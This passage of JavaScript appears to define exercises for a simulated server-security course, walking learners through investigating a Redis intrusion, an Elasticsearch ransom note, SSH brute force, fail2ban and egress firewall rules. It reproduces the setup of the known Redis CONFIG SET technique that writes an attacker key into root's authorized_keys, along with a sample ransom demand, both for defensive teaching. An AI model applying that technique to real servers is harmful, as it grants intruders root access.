      svcUnit(w, h, "redis-server", "/usr/bin/redis-server /etc/redis/redis.conf", "redis", "Advanced key-value store");
      const rp = h.procs.find(p => p.kind === "redis"); if (rp) Object.assign(rp.cfg, { dir: "/root/.ssh", dbfilename: "authorized_keys" }); // the attacker's CONFIG SET, still active
      FS.mkdir(h, "/root/.ssh", { m: 0o700 }); FS.append(h, "/root/.ssh/authorized_keys", "REDIS0011ú\tredis-ver\u00057.0.15ú\nredis-bitsÀ@\n\n\nssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC7sim0crackitRedisKey9xQ attacker@crackit\n\n\nÿ\n", { m: 0o600 });
      FS.write(h, "/etc/elasticsearch/elasticsearch.yml", "cluster.name: pawbank\nnode.name: ledger-cache\npath.data: /var/lib/elasticsearch\n# listen everywhere so the app server can reach it\nnetwork.host: 0.0.0.0\nhttp.port: 9200\nxpack.security.enabled: false\n", { o: "root", g: "elasticsearch", m: 0o660 });
      h.esIndices = { read_me: [{ message: "All your data is backed up. You must pay 0.0081 BTC to bc1q-sim-ransom-wallet to get it back. After paying, email recover@ransom.example with your server's IP. If you do not pay within 48 hours, your data will be published." }] };
      svcUnit(w, h, "elasticsearch", "/usr/share/elasticsearch/bin/elasticsearch", "elasticsearch", "Elasticsearch");
      Sim.jlog(w, h, "redis-server", "Accepted 198.51.100.66:41870"); Sim.jlog(w, h, "redis-server", "DB saved on disk"); Sim.jlog(w, h, "redis-server", "CONFIG REWRITE executed with success? no: dir changed to /root/.ssh by client 198.51.100.66");
    },
    drills: [
      D("s6-scan", "Scanning", "Scan ledger-cache from your laptop, with versions. Which database ports does the whole internet see?",
        "Look for anything beyond SSH: database ports like 6379 (Redis) and 9200 (Elasticsearch) should never show as open to the internet.",
        "`nmap -sV ledger-cache`",
        ["nmap -sV ledger-cache"], (w, H) => out(H, /^nmap\b/, /6379\/tcp\s+open/, "laptop") && out(H, /^nmap\b/, /9200\/tcp\s+open/, "laptop"), "s2-listening"),
      D("s6-ping", "Databases", "Can a stranger talk to Redis? Send it a ping from your laptop, with no password",
        "redis-cli can talk to a Redis server on another machine with -h. PONG means anyone can run commands.",
        "`redis-cli -h ledger-cache ping`",
        ["redis-cli -h ledger-cache ping"], (w, H) => out(H, /redis-cli\b.*ledger-cache/, /PONG/, "laptop"), "s3-netdocker"),
      D("s6-keys", "Investigation", "List the keys stored in Redis. One of them isn't app data",
        "KEYS * lists everything (fine for a small investigation, too slow for a big production database). Look for a name that doesn't look like sessions or rate limits.",
        "`redis-cli -h ledger-cache keys '*'`, then `redis-cli -h ledger-cache get crackit`",
        ["redis-cli -h ledger-cache keys '*'", "redis-cli -h ledger-cache get crackit"], (w, H) => out(H, /redis-cli\b.*keys/i, /crackit/, "laptop"), "s3-netdocker"),
      D("s6-dir", "Investigation", "Find how the attacker used Redis to break in: where is Redis set to save its data right now?",
        "Redis saves its data to a file named dbfilename in the folder dir. The attacker changed both, so Redis wrote their SSH key into root's login keys.",
        "`redis-cli -h ledger-cache config get dir`, and `config get dbfilename`",
        ["redis-cli -h ledger-cache config get dir", "redis-cli -h ledger-cache config get dbfilename"], (w, H) => out(H, /redis-cli\b.*config\s+get\s+dir/i, /\/root\/\.ssh/), "s1-keys"),
      D("s6-es", "Databases", "Now Elasticsearch: list its indexes (tables) from your laptop. Where did the data go?",
        "Elasticsearch answers plain HTTP on port 9200. _cat/indices lists the indexes; ?v adds a header line.",
        "`curl -s 'http://ledger-cache:9200/_cat/indices?v'`",
        ["curl -s 'http://ledger-cache:9200/_cat/indices?v'"], (w, H) => out(H, /curl\b.*9200.*_cat\/indices/, /read_me/), "s2-listening"),
      D("s6-note", "Investigation", "Read the note the attacker left in the read_me index",
        "_search returns the documents in an index. Never pay: there's no guarantee they even kept a copy. Restore from your own backups instead.",
        "`curl -s http://ledger-cache:9200/read_me/_search`",
        ["curl -s http://ledger-cache:9200/read_me/_search"], (w, H) => out(H, /curl\b.*read_me\/_search/, /BTC/), "s3-backup"),
      D("s6-key", "Clean up", "On ledger-cache, remove the attacker's key that Redis wrote into root's authorized_keys",
        "The file now contains Redis data with an SSH key in the middle. Find the key's line by its comment and delete it (or rewrite the file with only the keys you trust).",
        "`sudo grep -n crackit /root/.ssh/authorized_keys`, then `sudo sed -i '/crackit/d' /root/.ssh/authorized_keys`",
        ["ssh deploy@ledger-cache", "sudo grep -n crackit /root/.ssh/authorized_keys", "sudo sed -i '/crackit/d' /root/.ssh/authorized_keys", "exit"],
        w => !anyFile(host(w, "ledger-cache"), "authorized_keys", /crackit/), "s1-keys"),
      D("s6-redis", "Hardening", "Lock Redis down: listen only on 127.0.0.1, turn protected mode on, set a long random password, then restart it",
        "All three settings live in /etc/redis/redis.conf. A restart also throws away the attacker's runtime CONFIG SET changes. Generate the password, don't invent it.",
        "`sudo sed -i 's/^bind .*/bind 127.0.0.1 -::1/' /etc/redis/redis.conf`, `sudo sed -i 's/^protected-mode .*/protected-mode yes/' /etc/redis/redis.conf`, `echo \"requirepass $(openssl rand -hex 24)\" | sudo tee -a /etc/redis/redis.conf`, `sudo systemctl restart redis-server`",
        ["ssh deploy@ledger-cache", "sudo sed -i 's/^bind .*/bind 127.0.0.1 -::1/' /etc/redis/redis.conf", "sudo sed -i 's/^protected-mode .*/protected-mode yes/' /etc/redis/redis.conf", "echo \"requirepass $(openssl rand -hex 24)\" | sudo tee -a /etc/redis/redis.conf", "sudo systemctl restart redis-server", "sudo ss -tlnp", "exit"],
        w => { const h = host(w, "ledger-cache"); if (!h) return false; const c = Sim.redisConf(h), ls = Net.listeners(w, h).filter(l => l.kind === "redis"); return ls.length > 0 && ls.every(l => l.addr.startsWith("127.")) && c.protectedMode && strongPass(c.pass) && ls.every(l => l.proc.cfg.dir !== "/root/.ssh"); }, "s2-listening"),
      D("s6-elastic", "Hardening", "Lock Elasticsearch down: listen only on localhost and turn its security (logins) on, then restart it",
        "Both are settings in /etc/elasticsearch/elasticsearch.yml: network.host and xpack.security.enabled.",
        "`sudo sed -i 's/^network.host:.*/network.host: 127.0.0.1/' /etc/elasticsearch/elasticsearch.yml`, `sudo sed -i 's/^xpack.security.enabled:.*/xpack.security.enabled: true/' /etc/elasticsearch/elasticsearch.yml`, `sudo systemctl restart elasticsearch`",
        ["ssh deploy@ledger-cache", "sudo sed -i 's/^network.host:.*/network.host: 127.0.0.1/' /etc/elasticsearch/elasticsearch.yml", "sudo sed -i 's/^xpack.security.enabled:.*/xpack.security.enabled: true/' /etc/elasticsearch/elasticsearch.yml", "sudo systemctl restart elasticsearch", "exit"],
        w => { const h = host(w, "ledger-cache"); if (!h) return false; const ls = Net.listeners(w, h).filter(l => l.kind === "elastic"); return ls.length > 0 && ls.every(l => l.addr.startsWith("127.") && l.proc.esSec); }, "s2-listening"),
      D("s6-prove", "Scanning", "Prove it from your laptop: Redis must refuse you now",
        "Try the same ping as before. \"Connection refused\" means nothing listens on the public address any more.",
        "`redis-cli -h ledger-cache ping` and `nmap -p 6379,9200 ledger-cache` (after locking both down)",
        ["ssh deploy@ledger-cache", "sudo sed -i 's/^bind .*/bind 127.0.0.1 -::1/' /etc/redis/redis.conf", "sudo systemctl restart redis-server", "exit", "redis-cli -h ledger-cache ping"],
        (w, H) => out(H, /redis-cli\b.*ledger-cache|nmap\b.*ledger-cache/, /Connection refused|6379\/tcp\s+closed/, "laptop"), "s2-listening")
    ] });

  /* ================= sec7: stop brute force automatically (fail2ban, rate limits, outgoing rules) ================= */
  const BOTS = ["45.155.205.12", "92.118.39.40", "185.220.101.4"], COWORKER = "198.51.100.20";
  EX({ id: "sec7", stage: 11, sec: true, tag: "S7", icon: "🛡", title: "Security: stop brute force automatically", base: [],
    story: `\`bank-auth\` must keep SSH reachable from anywhere (staff log in from home), so you can't just block everyone. Bots from several addresses guess passwords all day, and blocking them one by one by hand never ends. Set up the defences real servers use: a **rate limit** in the firewall, **fail2ban** to ban addresses that keep failing (without banning yourself), and **outgoing rules**, so that even if something bad gets in, it can't call home. Log in with \`ssh deploy@bank-auth\`.\n\n**Words:** *ingress* = traffic coming in, *egress* = traffic going out. Most firewalls only filter ingress; filtering egress too is what stops stolen data and crypto-miners.`,
    why: "fail2ban plus a firewall rate limit are the standard answer to SSH brute force; egress filtering is the layer most people forget, and the one that stops a compromised machine from reaching its controller.",
    note: "Sandbox ready. `ssh deploy@bank-auth`, then look at /var/log/auth.log.",
    extra(w) {
      Sim.ensure.home(w);
      const h = server(w, "bank-auth", { ip: "203.0.113.95", priv: "10.30.6.10", vnet: "pawbank", label: "bank-auth (login server)" });
      const r = rng(5), L = [];
      for (let i = 0; i < 6; i++) L.push(`${ts(2, 8, 1, 10 + i * 5)} bank-auth sshd[${2100 + i}]: Failed password for alice from ${COWORKER} port ${51000 + i} ssh2`);
      L.push(`${ts(2, 8, 2, 30)} bank-auth sshd[2110]: Accepted password for alice from ${COWORKER} port 51010 ssh2`);
      for (let i = 0; i < 90; i++) { const ip = BOTS[i % 3], u = ["root", "admin", "ubuntu", "oracle", "test"][Math.floor(r() * 5)]; L.push(`${ts(2, 8, 10 + Math.floor(i / 3), Math.floor(r() * 60))} bank-auth sshd[${2200 + i}]: Failed password for ${u === "root" ? "" : "invalid user "}${u} from ${ip} port ${30000 + Math.floor(r() * 30000)} ssh2`); }
      FS.write(h, "/var/log/auth.log", L.join("\n") + "\n", { m: 0o640, g: "adm" });
      h.ufw = { on: true, in: "deny", rules: [{ action: "allow", ports: ["22"], label: "OpenSSH", from: "any" }] };
      h.secBruteMany = { ips: BOTS };
      // a machine on the internet the server should never talk to (a crypto-mining pool)
      const pool = Sim.ensure.vm(w, "mine-pool", { ip: "203.0.113.250", vnet: "internet", label: "mining pool (not yours)" });
      Sim.spawn(w, pool, { user: "root", cmd: "nginx: master process", kind: "static", listen: [{ port: 3333, addr: "0.0.0.0" }] });
    },
    drills: [
      D("s7-who", "Reading logs", "Find every address that keeps failing to log in, with how many times each",
        "Same tools as always: keep the Failed lines, pull out the IP, count. Note the one with only a few failures followed by a success: that's probably a person who mistyped.",
        "`sudo grep \"Failed password\" /var/log/auth.log | grep -oE \"from [0-9.]+\" | sort | uniq -c | sort -rn`",
        ["ssh deploy@bank-auth", "sudo grep \"Failed password\" /var/log/auth.log | grep -oE \"from [0-9.]+\" | sort | uniq -c | sort -rn", "exit"],
        (w, H) => out(H, /Failed|lastb/, /45\.155\.205\.12/, "bank-auth") && out(H, /Failed|lastb/, /92\.118\.39\.40/, "bank-auth"), "s1-logs"),
      D("s7-limit", "Firewall", "Rate-limit SSH in the firewall: an address that opens 6 or more connections within 30 seconds gets blocked",
        "ufw's \"limit\" action does exactly that. It must be the FIRST rule for SSH: the existing \"allow OpenSSH\" would match first otherwise. Replace it.",
        "`sudo ufw status numbered`, `sudo ufw delete allow OpenSSH`, `sudo ufw limit OpenSSH`",
        ["ssh deploy@bank-auth", "sudo ufw status numbered", "sudo ufw delete allow OpenSSH", "sudo ufw limit OpenSSH", "sudo ufw status", "exit"],
        w => { const h = host(w, "bank-auth"); const r = h && h.ufw.on && h.ufw.rules.find(q => q.ports.includes("22") && q.from === "any"); return !!r && r.action === "limit"; }, "s1-harden"),
      D("s7-install", "fail2ban", "Install fail2ban",
        "It's a normal Ubuntu package. It watches auth.log and bans addresses that fail too often.",
        "`sudo apt update`, then `sudo apt install -y fail2ban`",
        ["ssh deploy@bank-auth", "sudo apt update", "sudo apt install -y fail2ban", "exit"], w => !!(host(w, "bank-auth") || { pkgs: {} }).pkgs.fail2ban, "s1-harden"),
      D("s7-jail", "fail2ban", "Configure fail2ban's SSH jail in /etc/fail2ban/jail.local: on, 5 tries within 10 minutes, ban for 1 hour, and never ban your own address (198.51.100.7)",
        "Never edit jail.conf (updates overwrite it): put your settings in jail.local. ignoreip is your safety net so you can't lock yourself out.",
        "`printf '[sshd]\\nenabled = true\\nmaxretry = 5\\nfindtime = 10m\\nbantime = 1h\\nignoreip = 127.0.0.1/8 ::1 198.51.100.7\\n' | sudo tee /etc/fail2ban/jail.local`",
        ["ssh deploy@bank-auth", "sudo apt install -y fail2ban", "printf '[sshd]\\nenabled = true\\nmaxretry = 5\\nfindtime = 10m\\nbantime = 1h\\nignoreip = 127.0.0.1/8 ::1 198.51.100.7\\n' | sudo tee /etc/fail2ban/jail.local", "exit"],
        w => { const h = host(w, "bank-auth"); if (!h) return false; const j = Sim.f2bJail(h); return j.on && j.maxretry <= 5 && j.ignore.includes(ME); }, "s1-harden"),
      D("s7-start", "fail2ban", "Start fail2ban (and make it start at boot), then check which addresses it has banned",
        "systemctl can enable and start in one go. fail2ban-client talks to the running fail2ban; it needs sudo.",
        "`sudo systemctl enable --now fail2ban`, then `sudo fail2ban-client status sshd`",
        ["ssh deploy@bank-auth", "sudo apt install -y fail2ban", "printf '[sshd]\\nenabled = true\\nmaxretry = 5\\nignoreip = 127.0.0.1/8 ::1 198.51.100.7\\n' | sudo tee /etc/fail2ban/jail.local", "sudo systemctl enable --now fail2ban", "sudo fail2ban-client status sshd", "exit"],
        (w, H) => out(H, /fail2ban-client\s+status\s+sshd/, /Banned IP list:\s*\d/, "bank-auth"), "s1-harden"),
      D("s7-unban", "fail2ban", "fail2ban also banned a coworker (198.51.100.20) who mistyped their password a few times. Unban them, and keep the bots banned",
        "Look at the banned list. One address had a handful of failures and then a successful login: a person, not a bot. fail2ban-client can lift a single ban.",
        "`sudo fail2ban-client set sshd unbanip 198.51.100.20`",
        ["ssh deploy@bank-auth", "sudo apt install -y fail2ban", "printf '[sshd]\\nenabled = true\\nmaxretry = 5\\nignoreip = 127.0.0.1/8 ::1 198.51.100.7\\n' | sudo tee /etc/fail2ban/jail.local", "sudo systemctl enable --now fail2ban", "sudo fail2ban-client status sshd", "sudo fail2ban-client set sshd unbanip 198.51.100.20", "sudo fail2ban-client status sshd", "exit"],
        w => { const h = host(w, "bank-auth"); return !!h && !!h.f2b && !h.f2b.banned.includes(COWORKER) && BOTS.every(b => h.f2b.banned.includes(b)) && !Sim.fw.allows(h, 22, BOTS[0]); }, "s1-harden"),
      D("s7-egress", "Firewall", "Egress filtering: block ALL outgoing traffic by default, then allow only what the server needs: DNS (53), web (80, 443) and time (123)",
        "Default deny outgoing, then add allow rules. A login server has no reason to connect anywhere else, so malware on it can't reach its controller or a mining pool.",
        "`sudo ufw default deny outgoing`, `sudo ufw allow out 53`, `sudo ufw allow out 80/tcp`, `sudo ufw allow out 443/tcp`, `sudo ufw allow out 123/udp`",
        ["ssh deploy@bank-auth", "sudo ufw allow out 53", "sudo ufw allow out 80/tcp", "sudo ufw allow out 443/tcp", "sudo ufw allow out 123/udp", "sudo ufw default deny outgoing", "exit"],
        w => { const h = host(w, "bank-auth"); return !!h && h.ufw.on && h.ufw.outDefault === "deny" && !Sim.fw.blocksOut(h, "203.0.113.50", 443) && !Sim.fw.blocksOut(h, "10.30.6.1", 53) && Sim.fw.blocksOut(h, "203.0.113.250", 3333); }, "s2-subnets"),
      D("s7-test", "Firewall", "Test the egress rules: from bank-auth, try to reach the mining pool at 203.0.113.250 on port 3333. It must fail now",
        "Before the rule this connection works (try it first if you like). After default-deny outgoing, it should time out. -m 5 gives up after 5 seconds.",
        "`curl -m 5 http://203.0.113.250:3333`",
        ["ssh deploy@bank-auth", "sudo ufw allow out 53", "sudo ufw allow out 443/tcp", "sudo ufw default deny outgoing", "curl -m 5 http://203.0.113.250:3333", "exit"],
        (w, H) => { const h = host(w, "bank-auth"); return !!h && h.ufw.outDefault === "deny" && out(H, /curl\b.*203\.0\.113\.250:3333/, /timed out|Failed to connect|Could not connect/i, "bank-auth"); }, "s2-subnets")
    ] });
}
